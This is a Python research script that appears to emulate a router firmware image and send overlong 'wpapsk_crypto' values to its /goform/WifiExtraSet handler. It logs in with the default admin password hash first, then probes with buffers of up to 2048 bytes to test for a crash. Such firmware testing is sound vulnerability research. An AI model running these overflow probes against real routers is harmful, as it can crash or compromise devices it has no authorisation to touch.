"""One-off manual dynamic probe: does /goform/WifiExtraSet accept wpapsk_crypto?"""
import json
import urllib.error
import urllib.parse
import urllib.request
import http.cookiejar
from pathlib import Path

from mango.dynamic.adapter_executor import AdapterExecutor
from mango.dynamic import runtime_env

ROOT = "/home/vboxuser/ac20-rootfs-clean-20261228e"
HOST = "192.168.0.1"
PORT = 80
adapter = json.loads(Path("/tmp/v33-accepted.json").read_text(encoding="utf-8"))
runtime_env.ensure_proc_mounts(ROOT, log=print)
exe = AdapterExecutor(ROOT, timeout=4, http_host=HOST, http_port=PORT)
print("preflight", exe.preflight(adapter))
exe_result = exe.finalize_acceptance(adapter, exe.run(adapter))
print("adapter", exe_result.get("status"), exe_result.get("accepted"))
try:
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(jar))

    def post(path, body, timeout=4):
        request = urllib.request.Request(
            f"http://{HOST}{path}", data=body.encode("utf-8"),
            headers={"Content-Type": "application/x-www-form-urlencoded",
                     "Connection": "close"})
        try:
            response = opener.open(request, timeout=timeout)
            raw = response.read(120)
            return f"HTTP {response.status} {raw[:80]!r}"
        except Exception as exc:                              # noqa: BLE001
            return f"ERR {type(exc).__name__}: {exc}"

    login_body = urllib.parse.urlencode({
        "username": "admin",
        "password": "21232f297a57a5a743894a0e4a801fc3"})
    print("login", post("/login/Auth", login_body))
    probes = []
    for length in (64, 128, 256, 512, 1024, 2048):
        probes.append((f"wl_mode=ap&wpapsk_crypto={'A' * length}", length))
    for length in (64, 128, 256, 512, 1024, 2048):
        probes.append((f"wpapsk_crypto={'A' * length}", length))
    for body, length in probes:
        response = post("/goform/WifiExtraSet", body)
        print("probe", length, body[:36], "->", response)
        if str(response).startswith("ERR"):
            break
    print("control after probes: /goform/SetIpMacBind ->",
          post("/goform/SetIpMacBind", "bindnum=1&list=A%0DB%0DC"))
finally:
    try:
        exe.terminate_children()
    except Exception:                                         # noqa: BLE001
        pass
    try:
        exe.cleanup_interfaces()
    except Exception:                                         # noqa: BLE001
        pass
    try:
        runtime_env.release_proc_mounts(ROOT, log=print)
    except Exception:                                         # noqa: BLE001
        pass
